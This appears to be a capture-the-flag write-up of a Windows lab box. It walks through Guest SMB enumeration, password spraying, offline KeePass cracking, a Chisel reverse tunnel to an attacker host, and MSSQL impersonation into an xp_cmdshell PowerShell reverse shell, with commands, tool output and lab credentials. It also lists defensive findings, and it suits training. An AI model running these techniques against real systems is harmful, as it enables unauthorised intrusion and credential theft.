

![New-Hire-01](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-01.png)

> [!INFO] 🎯 Target Profile
> | Field | Value |
> | --- | --- |
> | **Platform** | Hack Smarter / CTF Lab |
> | **OS** | Windows Server 2022 — Build 20348 |
> | **Hostname** | `WIN-0MTGMLVOBBO` |
> | **Target IP** | `10.0.19.81` |
> | **Difficulty** | Medium |
> | **Domain** | None — workgroup-joined, no Active Directory |
> | **Outcome** | User shell as `fred.green` → service account `sysadmin` via MSSQL; `Administrator` credential recovered but never validated |

## 📑 Contents

- [[#Engagement Overview]]
- [[#1. Initial Reconnaissance]]
- [[#2. SMB Guest Authentication]]
- [[#3. SMB Share Enumeration]]
- [[#4. HR Share Investigation]]
- [[#5. Username Enumeration via RID Brute-Force]]
- [[#6. Password Spraying — Round 1]]
- [[#7. IT Share Access]]
- [[#8. KeePass Database Extraction and Offline Cracking]]
- [[#9. Credential Discovery — fred.green]]
- [[#10. Password Spraying — Round 2]]
- [[#11. WinRM Initial Access]]
- [[#12. Post-Exploitation Enumeration]]
- [[#13. Internal MSSQL Discovery & Chisel Port Forwarding]]
- [[#14. MSSQL Enumeration and Login Impersonation]]
- [[#15. xp_cmdshell Command Execution]]
- [[#16. Local Credential Discovery — ssh.lnk]]
- [[#Attack Chain Summary]]
- [[#Key Security Findings]]
- [[#Lessons Learned]]
- [[#References]]

---

## Engagement Overview

> [!INFO] 🧭 The Box
> New Hire is a standalone, non-domain-joined Windows Server 2022 host built around a corporate onboarding theme. There is no Active Directory domain in play — every "domain" field returned by SMB tooling is just the computer name, and every account enumerated is local to the box.

The attack chain is a credential ladder: an anonymously readable HR share leaks a temporary onboarding password, which sprays onto two local accounts. One of those accounts can read a second share holding a KeePass 1.x vault, which — once cracked offline — yields a second, unlabeled credential that sprays onto a third account with WinRM access. From that foothold, an internal-only MSSQL instance is reached by tunnelling back through the existing shell, and a SQL `IMPERSONATE` grant on `sa` is abused to get command execution via `xp_cmdshell`. The final piece of evidence collected — a parsed `.lnk` shortcut — surfaces a password candidate for the local `Administrator` account that had not yet been validated at the point my notes stop.

```text
Guest SMB → HR share (temp password) → Password spray → tim.torner / jose.castillo
→ IT share → KeePass DB (cracked offline) → fred.green (WinRM)
→ Internal MSSQL discovery → Chisel tunnel → sa IMPERSONATE → xp_cmdshell
→ reverse shell as the "sysadmin" service account
→ ssh.lnk parsing → candidate Administrator credential (unverified)
```

---

## 1. Initial Reconnaissance

A `rustscan` sweep against the full port range, piped into `nmap` for service/version detection, was used to get an initial picture of the host:

```text
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
```

```text
Open 10.0.19.81:139
Open 10.0.19.81:135
Open 10.0.19.81:445
Open 10.0.19.81:3389
Open 10.0.19.81:5985
Open 10.0.19.81:49669

PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49669/tcp open  msrpc         Microsoft Windows RPC

| rdp-ntlm-info:
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```

> [!TIP] 🔎 Two details worth flagging before moving on
> - **135/139/445 (RPC + SMB)** and **5985 (WinRM)** confirm this is a workgroup-joined server rather than a domain controller — 389/88/53 are absent. 3389 (RDP) is open but never came into play in this chain; the whole path runs through SMB, WinRM and, later, a pivoted MSSQL connection.
> - **`Message signing enabled but not required`** on SMB means the server will accept unsigned SMB traffic. It wasn't abused here, but it's the kind of finding worth noting in a report because it is a prerequisite for SMB relay attacks.

Nothing on this port list hints at a database at this stage — that only becomes relevant once a foothold is reached (see [[#13. Internal MSSQL Discovery & Chisel Port Forwarding|Section 13]]).

---

## 2. SMB Guest Authentication

With SMB open and no credentials in hand, the first move on any Windows host like this is to check whether the built-in `Guest` account is enabled and unauthenticated (null) sessions are permitted:

```bash
nxc smb 10.0.19.81 -u 'Guest' -p ''
```

![New-Hire-02](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-02.png)

The `[+]` against `WIN-0MTGMLVOBBO\Guest:` confirms the login succeeded with a blank password. This single result is what makes the rest of the enumeration possible without touching RDP — the Guest account on this box is handed enough RPC and SMB access to read share listings, cycle through RIDs, and read at least one share outright.

Since the host was only reachable by IP, I generated an `/etc/hosts` entry via the same guest session so SMB/Kerberos-style name resolution behaved consistently for later tools:

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' --generate-hosts-file host
```

![New-Hire-03](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-03.png)

---

## 3. SMB Share Enumeration

With Guest access confirmed, the next step is to see which shares that account can actually read:

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' --shares
```

![New-Hire-04](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-04.png)

| Share | Guest Permissions | Remark |
| --- | --- | --- |
| ADMIN$ | — | Remote Admin |
| C$ | — | Default share |
| **HR** | **READ** | |
| IPC$ | READ | Remote IPC |
| IT | — (listed, no read yet) | |

Two non-default shares stand out: `HR` is readable immediately as Guest, and `IT` exists but isn't readable yet. `IT` is flagged here because it comes back into play once a real (non-Guest) account is obtained in [[#7. IT Share Access|Section 7]].

---

## 4. HR Share Investigation

`HR` being Guest-readable is the actual entry point. Rather than browsing the share manually, I used NetExec's `spider_plus` module to recursively crawl every readable share and pull a full copy of the files down, along with a JSON manifest of what it found:

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=.
```

The module writes a per-host JSON index of every file it touched, which doubles as a quick inventory of what's worth reading:

![New-Hire-05](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-05.png)

Four files came back out of `HR`: two PDFs, a `.doc`, and a small `.eml` (email) file. Each was inspected in turn.

**`New_Employees.pdf`** turned out to be an internal HR announcement listing a batch of new starters:

![New-Hire-06](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-06.png)

| New Hire | Department |
| --- | --- |
| Alvin Glein | Finance |
| Jen Daya | Data Analyst |
| Tim Torner | Junior Helpdesk |
| Jose Castillo | Sales |

Signed off by **Lynda Smith, Human Resources** — a name that matters in a moment.

**`employees.eml`** is where the HR share earns its keep. It's an email from `fred.green@megacorp.com` to `lynda.smith@megacorp.com`, confirming the temporary password issued to the batch of new accounts above:

![New-Hire-07](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-07.png)

> [!QUOTE] 📧 `employees.eml`
> **From:** Fred Green `<fred.green@megacorp.com>`
> **To:** Lynda Smith `<lynda.smith@megacorp.com>`
> **Subject:** Employees
>
> Accounts for new employees have been set up, temporary password is `MegaCorp2026!`
>
> They will have to change the password once they login.

This single email supplies both the password (`MegaCorp2026!`) that gets sprayed in [[#6. Password Spraying — Round 1|Section 6]] and the `firstname.lastname`-style naming convention (`fred.green`) that later identifies the username behind an otherwise anonymous vault entry in [[#10. Password Spraying — Round 2|Section 10]].

(`PerformanceReport.pdf` and `Recommendation.doc` were also reviewed but didn't contain anything that fed into the rest of the chain.)

---

## 5. Username Enumeration via RID Brute-Force

> [!NOTE] Why RID cycling works
> A temporary password is only useful against real account names. Rather than guessing, I used SMB's RID-cycling behaviour to enumerate every local account on the box. Windows resolves a SID to a username (and vice versa) through the `LSA_LookupSids`/`LookupNames` RPC calls, and on many hosts — this one included — an unauthenticated or Guest session is still allowed to make that call. Each local account has a fixed, well-known RID range starting at 500 (Administrator) and 501 (Guest), with user-created accounts starting at 1000, so walking the RID space with a known-working session reveals every account without needing a single valid credential first.

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' --rid-brute
```

![New-Hire-08](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-08.png)

```text
500: WIN-0MTGMLVOBBO\Administrator (SidTypeUser)
501: WIN-0MTGMLVOBBO\Guest (SidTypeUser)
503: WIN-0MTGMLVOBBO\DefaultAccount (SidTypeUser)
504: WIN-0MTGMLVOBBO\WDAGUtilityAccount (SidTypeUser)
513: WIN-0MTGMLVOBBO\None (SidTypeGroup)
1000: WIN-0MTGMLVOBBO\tim.torner (SidTypeUser)
1001: WIN-0MTGMLVOBBO\jose.castillo (SidTypeUser)
1002: WIN-0MTGMLVOBBO\fred.green (SidTypeUser)
1003: WIN-0MTGMLVOBBO\SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO (SidTypeAlias)
1005: WIN-0MTGMLVOBBO\sysadmin (SidTypeUser)
```

Two accounts here line up directly with the HR documents: `tim.torner` and `jose.castillo` match two of the four names from `New_Employees.pdf`, and `fred.green` matches the sender of the password email. A fifth account, `sysadmin`, doesn't show up anywhere in the HR documents — it resurfaces much later as the Windows account the MSSQL service runs under (see [[#15. xp_cmdshell Command Execution|Section 15]]). The `SQLServer2005SQLBrowserUser$` alias is also worth noting at this point — it's the first hint that a SQL Server instance is installed on the box, even though no SQL port was visible externally in the nmap scan.

I redirected this output to a file (`Usersnames`) and extracted just the account names into a clean list for spraying:

```bash
grep 'SidTypeUser' Usersnames | awk -F'\\' '{print $2}' | awk '{print $1}' | tee users.txt
```

![New-Hire-09](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-09.png)

```text
Administrator
Guest
DefaultAccount
WDAGUtilityAccount
tim.torner
jose.castillo
fred.green
sysadmin
```

---

## 6. Password Spraying — Round 1

With a username list and the temporary password from the HR email, I sprayed `MegaCorp2026!` across every account, using `--continue-on-success` so NetExec doesn't stop at the first hit:

```bash
nxc smb 10.0.19.81 -u users.txt -p 'MegaCorp2026!' --continue-on-success
```

![New-Hire-10](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-10.png)

```text
[-] WIN-0MTGMLVOBBO\Administrator:MegaCorp2026! STATUS_LOGON_FAILURE
[-] WIN-0MTGMLVOBBO\Guest:MegaCorp2026! STATUS_LOGON_FAILURE
[+] WIN-0MTGMLVOBBO\DefaultAccount:MegaCorp2026! (Guest)
[+] WIN-0MTGMLVOBBO\WDAGUtilityAccount:MegaCorp2026! (Guest)
[+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
[+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
[-] WIN-0MTGMLVOBBO\fred.green:MegaCorp2026! STATUS_LOGON_FAILURE
[-] WIN-0MTGMLVOBBO\sysadmin:MegaCorp2026! STATUS_LOGON_FAILURE
```

> [!WARNING] Read `(Guest)` as a failure, not a hit
> Four lines show `[+]`, but two of them — `DefaultAccount` and `WDAGUtilityAccount` — are tagged `(Guest)`. That tag means the credential was actually **rejected**, and the server silently fell back to an anonymous Guest session rather than returning an explicit failure; it is not a successful login with those passwords. The two genuine hits are `tim.torner` and `jose.castillo`, which log in with no fallback tag at all. Both of these are new-hire accounts from the HR PDF who, per the onboarding email, had not yet changed their temporary password.

---

## 7. IT Share Access

Re-running the share enumeration as a real account (`tim.torner`) immediately shows a difference from the Guest-only view:

```bash
nxc smb 10.0.19.81 -u 'tim.torner' -p 'MegaCorp2026!' --shares
```

![New-Hire-11](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-11.png)

`IT` now reports `READ` for this user, where it showed nothing for Guest. Connecting to it directly:

```bash
smbclient //10.0.19.81/IT -U 'WIN-0MTGMLVOBBO/tim.torner'
```

![New-Hire-12](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-12.png)

```text
cisco_b_install-guide.pdf
Database.kdb
Exchange_migration.pdf
PsExec64.exe
putty.exe
readerdc_es_xa_crd_install.exe
Service proposal.pdf
```

Most of this is noise — install guides and utility binaries that don't lead anywhere. `Database.kdb` is the one file worth pulling: the extension is the legacy KeePass 1.x database format (distinct from the modern `.kdbx` format used by KeePass 2.x), and a password database sitting on a file share is worth cracking regardless of which account put it there.

---

## 8. KeePass Database Extraction and Offline Cracking

KeePass 1.x databases are encrypted containers — a master password (optionally combined with a key file, not present here) derives the key that unlocks every entry inside. The hash extracted from a `.kdb` file encodes the KDF round count and salt, which lets John the Ripper (or Hashcat) attempt an offline brute-force/dictionary attack against the master password without ever touching the live host again.

```bash
keepass2john Database.kdb > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

![New-Hire-13](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-13.png)

```text
Loaded 1 password hash (KeePass [AES/Argon2 256/256 AVX2])
Cost 1 (t (rounds)) is 600000 for all loaded hashes
princess         (Database.kdb)
```

> [!TIP] 💡 KDF rounds don't rescue a weak password
> The hash reports 600,000 key-derivation rounds, which is a meaningful cost per guess — but it doesn't matter when the master password is `princess`, a top-ten entry in `rockyou.txt`. John recovers it almost instantly despite the round count, which is the real lesson here: KDF rounds slow down an attacker linearly, but they do nothing to protect a password that was already weak to begin with.

With the master password in hand, the vault opens cleanly in KeePassXC:

![New-Hire-14](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-14.png)

| # | Group | Title | Username | Password |
| --- | --- | --- | --- | --- |
| 1 | Windows | Fred Green | *(none)* | `7ERRI9Q0YEfvJYF` |
| 2 | Windows | — | testaccount | `noodlebooger90000` |
| 3 | Windows | — | legacyadmin | `hrCrazh5zKagLPQiD6wM` |

Three credentials come out of this vault, and notably the first entry has a **title** (`Fred Green`) but no username field populated at all — the password is orphaned from any explicit account name inside the vault itself.

---

## 9. Credential Discovery — fred.green

The entry titled "Fred Green" is the one worth testing first: it's the same name that signed the password-disclosure email in [[#4. HR Share Investigation|Section 4]], and the RID brute-force in [[#5. Username Enumeration via RID Brute-Force|Section 5]] already confirmed a matching account, `fred.green`, exists on the box. The vault doesn't spell out the username, but the HR share and the RID walk together already supplied it.

---

## 10. Password Spraying — Round 2

Spraying all three recovered vault passwords against the full username list confirms it:

```bash
nxc smb 10.0.19.81 -u users.txt -p password --continue-on-success
```

*(`password` here is a local wordlist file containing the four passwords collected so far: `MegaCorp2026!`, `hrCrazh5zKagLPQiD6wM`, `noodlebooger90000`, and `7ERRI9Q0YEfvJYF`.)*

![New-Hire-15](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-15.png)

```text
[+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF
```

Every other combination fails. `fred.green` is confirmed with the password tied to the unlabeled "Fred Green" vault entry — `legacyadmin` and `testaccount` don't match any account on the box and appear to be dead ends (or decoys) in this particular chain.

> [!SUCCESS] 🔑 Credentials recovered so far
> | Account | Password | Source |
> | --- | --- | --- |
> | `tim.torner` | `MegaCorp2026!` | HR onboarding email (`employees.eml`) |
> | `jose.castillo` | `MegaCorp2026!` | HR onboarding email (`employees.eml`) |
> | `fred.green` | `7ERRI9Q0YEfvJYF` | KeePass vault entry "Fred Green" (`IT` share) |
> | *(unused)* `testaccount` | `noodlebooger90000` | KeePass vault |
> | *(unused)* `legacyadmin` | `hrCrazh5zKagLPQiD6wM` | KeePass vault |

---

## 11. WinRM Initial Access

`fred.green` was the account that mattered — of the three real users recovered, this is the one with WinRM (5985) access rather than just SMB:

```bash
evil-winrm -i 10.0.19.81 -u fred.green -p 7ERRI9Q0YEfvJYF
```

![New-Hire-16](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-16.png)

```text
*Evil-WinRM* PS C:\Users\fred.green\Documents> whoami /priv
PRIVILEGES INFORMATION
SeChangeNotifyPrivilege      Enabled
SeIncreaseWorkingSetPrivilege Enabled
```

This is the user flag / initial foothold. `whoami /priv` comes back with nothing interesting — no `SeImpersonatePrivilege`, no backup/restore rights, nothing a local privilege-escalation technique could abuse directly.

> [!WARNING] No local privileges to work with
> The only reason this account has a shell at all is membership in the built-in **Remote Management Users** group, which is what grants WinRM access without needing to be a local administrator. Any further escalation has to come from something the box is running, not from this token.

---

## 12. Post-Exploitation Enumeration

With no usable local privileges, the next step is figuring out what else is running on the box that wasn't visible from the outside:

```powershell
netstat -ano | findstr LISTENING
```

![New-Hire-17](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-17.png)

```text
TCP    0.0.0.0:135    LISTENING
TCP    0.0.0.0:445    LISTENING
TCP    0.0.0.0:1433   LISTENING
TCP    0.0.0.0:3389   LISTENING
TCP    0.0.0.0:5985   LISTENING
```

**Port 1433 (MSSQL)** never appeared in the original external nmap scan, which only showed 135/139/445/3389/5985/49669. Combined with the `SQLServer2005SQLBrowserUser$` alias surfaced during the RID brute-force in [[#5. Username Enumeration via RID Brute-Force|Section 5]], this confirms a SQL Server instance is installed and listening, but reachable only on the loopback/internal interface — it's firewalled from direct external access, which is exactly why it never showed up pre-foothold.

---

## 13. Internal MSSQL Discovery & Chisel Port Forwarding

Reaching a service that only listens internally from an external attacking position requires tunnelling through the shell already held. [Chisel](https://github.com/jpillora/chisel) is a fast TCP/UDP tunnel over HTTP that fits this well: it needs no inbound firewall exception on the target, only a single outbound connection back to the attacker.

On the attacking box, a Chisel server was started in reverse mode, which allows the client (on the target) to ask the server to forward a connection back to it:

```bash
chisel server -p 8000 --reverse
```

![New-Hire-18](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-18.png)

```text
server: Reverse tunnelling enabled
server: Listening on http://0.0.0.0:8000
```

The Chisel client binary was then transferred to the target over the existing WinRM session and run from there, requesting a **remote** forward: traffic hitting port 1433 on the *attacker's* machine (`R:1433`) gets tunnelled through to `127.0.0.1:1433` as seen from the *target's* perspective:

```powershell
./chisel.exe client 10.200.136.70:8000 R:1433:127.0.0.1:1433
```

![New-Hire-19](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-19.png)

```text
client: Connecting to ws://10.200.136.70:8000
client: Connected (Latency 267.8671ms)
```

With the tunnel up, `127.0.0.1:1433` on the attacking machine now transparently reaches the target's internal SQL Server instance.

---

## 14. MSSQL Enumeration and Login Impersonation

Impacket's `mssqlclient.py` was used to authenticate to the tunnelled instance with the Windows credentials already held for `fred.green`:

```bash
impacket-mssqlclient 'fred.green:7ERRI9Q0YEfvJYF'@127.0.0.1 -port 1433 -windows-auth
```

![New-Hire-20](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-20.png)

```text
[*] ACK: Result: 1 - Microsoft SQL Server  (17.0.1000)
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> enum_impersonate

execute as  database  permission_name  state_desc  grantee                       grantor
LOGIN       master    IMPERSONATE      GRANT       WIN-0MTGMLVOBBO\fred.green    sa
```

> [!DANGER] The privilege escalation is a permission, not an exploit
> `fred.green` connects as an effectively unprivileged `guest` on the `master` database, but has been explicitly granted `IMPERSONATE` on the `sa` login. SQL Server's `EXECUTE AS LOGIN` statement lets a principal assume the security context of another login it has been granted impersonation rights over — in this case, the most privileged login on the instance.

---

## 15. xp_cmdshell Command Execution

Taking on the `sa` context and re-enabling the (disabled by default) `xp_cmdshell` extended stored procedure gives direct OS command execution under whichever Windows account the SQL Server service itself runs as:

```sql
exec_as_login sa
enable_xp_cmdshell
xp_cmdshell whoami
```

![New-Hire-21](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-21.png)

```text
SQL (sa  dbo@master)> xp_cmdshell whoami
output
--------------------
win-0mtgmlvobbo\sysadmin
```

> [!NOTE] Two different things are called `sysadmin`
> `xp_cmdshell` shells out to `cmd.exe` under the context of the SQL Server service account — here, a local account literally named `sysadmin` (not to be confused with the SQL Server `sa`/sysadmin *role*; this is a Windows local account that happens to share the name). This lines up with the `sysadmin` entry seen back in the RID brute-force results in [[#5. Username Enumeration via RID Brute-Force|Section 5]].

To get an interactive shell rather than one-shot command execution, a base64-encoded PowerShell reverse shell payload was passed through the same stored procedure:

```sql
xp_cmdshell powershell -e <base64-encoded reverse shell payload>
```

![New-Hire-22](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-22.png)

A listener on the attacking box caught the callback:

![New-Hire-23](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-23.png)

```text
connect to [10.200.136.70] from (UNKNOWN) [10.0.19.81] 50004
whoami
win-0mtgmlvobbo\sysadmin
```

This confirms an interactive shell as the `sysadmin` service account, reachable purely through the SQL impersonation chain — no actual privilege-escalation exploit was needed, only a SQL Server permission that had been granted on purpose.

---

## 16. Local Credential Discovery — ssh.lnk

From the `sysadmin` shell, a look through the account's own profile turned up a single file in `Documents`:

```powershell
cd Documents
ls
```

```text
LastWriteTime        Length Name
5/22/2026  9:32 AM     1500 ssh.lnk
```

`.lnk` files store their target path and full command-line arguments as plaintext strings inside an otherwise binary structure, which means `type`-ing the file raw can leak the exact command it was built to run — including any arguments baked into the shortcut:

```powershell
type ssh.lnk
```

![New-Hire-24](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-24.png)

Buried in the binary noise, the shortcut's target command is legible:

```text
C:\Windows\System32\OpenSSH\ssh.exe admin@10.0.0.1 -p RRxcgEJSpZPnQAR90
```

Whoever created this shortcut appears to have used the `-p` flag to carry a password string rather than its actual purpose (`ssh`'s `-p` flag sets the connection **port**, not a password) — effectively storing a credential inside a desktop shortcut's argument list. Read strictly from the raw `.lnk` bytes shown in the screenshot, the recovered value is:

```text
RRxcgEJSpZPnQAR90
```

> [!WARNING] Unverified — where my notes stop
> This reads as a credential meant for the local `Administrator` account, matching the `admin@10.0.0.1` portion of the command. **This is where my original notes stop** — the password was identified but not yet tested against the `Administrator` account before I wrapped up this session.

---

## Attack Chain Summary

```text
STAGE 1 — Guest SMB → fred.green
Guest SMB session (null auth)
├─ HR share (READ) → spider_plus
│  ├─ New_Employees.pdf → new-hire names (tim.torner, jose.castillo, ...)
│  └─ employees.eml      → temp password: MegaCorp2026!
├─ RID brute-force (Guest) → full local account list → users.txt
└─ Password spray #1 (MegaCorp2026!) → tim.torner, jose.castillo valid
   └─ IT share (READ as tim.torner) → Database.kdb (KeePass 1.x)
      └─ keepass2john + john (rockyou.txt) → master password: princess
         └─ vault entry "Fred Green": 7ERRI9Q0YEfvJYF (no username)
            └─ RID list + HR email → username: fred.green
               └─ Password spray #2 → fred.green confirmed

STAGE 2 — fred.green → sysadmin
WinRM (5985) shell as fred.green
└─ netstat → MSSQL (1433) internal-only
   └─ Chisel reverse tunnel → 1433 reachable
      └─ impacket-mssqlclient → enum_impersonate
         └─ IMPERSONATE on sa → EXECUTE AS sa
            └─ xp_cmdshell → shell as "sysadmin"
               └─ ssh.lnk → candidate Administrator password (untested)
```

---

## Key Security Findings

> [!DANGER] 🔥 What made this chain possible
> - **Guest/null session enabled on SMB**, with RID-cycling permitted for that session — this alone exposed the complete local account list with zero credentials.
> - **Sensitive data stored on an anonymously readable share** (`HR`): a plaintext temporary password for a batch of real accounts, sent over email and left sitting in a share any Guest session can download.
> - **Shared/reused temporary password** across multiple new-hire accounts with no evidence of enforced rotation on at least two of them.
> - **Password manager database exposed on a network share**, protected only by a dictionary-weak master password despite a high (600,000) KDF round count.
> - **Excessive SQL Server permission grant**: a low-privilege Windows account held `IMPERSONATE` on `sa`, collapsing the distance between a WinRM foothold and command execution as the database service account.
> - **Credential stored in a desktop shortcut's argument string**, discoverable by anyone able to read the file as plaintext.

---

## Lessons Learned

> [!TIP] 🎓 The short version
> Nothing in this chain was an exploit. Every step was a permission, a default, or a file someone left where Guest could reach it — so the lessons here are about enumeration order and reading evidence carefully, not about tooling.

### 1. Read the business documents, not just the configs

The whole path started in `New_Employees.pdf` and `employees.eml`, not in a vulnerability. A Guest-readable file share is only valuable if every file on it is actually read.

### 2. Guest / null SMB is a first-class check, not a formality

One blank-password login returned share listings, the complete RID walk, and READ on `HR`. On a workgroup host that is the highest-yield single command available.

### 3. `(Guest)` in spray output means rejected, not valid

`DefaultAccount` and `WDAGUtilityAccount` printed `[+]` after silently falling back to anonymous. Two of the four "hits" were failures; only `tim.torner` and `jose.castillo` ever authenticated. Confirming one hit manually is cheaper than losing an account to lockout.

### 4. KDF rounds are not a password policy

600,000 rounds fell in seconds to `princess`. Recognising `.kdb` as KeePass 1.x (not `.kdbx`) is what made `keepass2john` the obvious next move instead of an overlooked file.

### 5. A credential without a username is half a credential

Vault entry #1 had a title (`Fred Green`) and no username field. It only became a login because the HR email's `firstname.lastname` convention was cross-referenced with the RID list — the vault alone would have left it unusable.

### 6. Scan from the inside once you have a shell

`1433` never appeared in the external nmap scan. Running `netstat -ano` and filtering for `LISTENING` from the WinRM session found it in one command. Loopback-bound services stay invisible from the perimeter.

### 7. `xp_cmdshell` lands as the service account, not as `sa`

SQL's `sa` is a login; the shell was a Windows local account coincidentally named `sysadmin`. Identifying the SQL service identity first tells you what the shell will be before you run anything, and avoids misreading the `whoami` output.

### 8. Shortcut arguments are a credential store

`type ssh.lnk` leaked a full command line, including a password smuggled into the `-p` argument (which sets the port, not a password). One `type` against a user profile is a very cheap check.

### 9. A reverse tunnel beats touching the firewall

`R:1433:127.0.0.1:1433` needed nothing but outbound traffic from the target. Chisel's `--reverse` mode reached an internal-only service without a single firewall rule change or a second foothold.

---
## References

- [RustScan (GitHub)](https://github.com/bee-san/RustScan)
- [NetExec (GitHub)](https://github.com/Pennyw0rth/NetExec)
- [Impacket - mssqlclient.py](https://github.com/fortra/impacket)
- [Chisel (GitHub)](https://github.com/jpillora/chisel)
- [John the Ripper](https://www.openwall.com/john/)
- [KeePassXC documentation](https://keepassxc.org/docs/)

---

**🏷️ Tags:** `lab` `ctf` `windows`

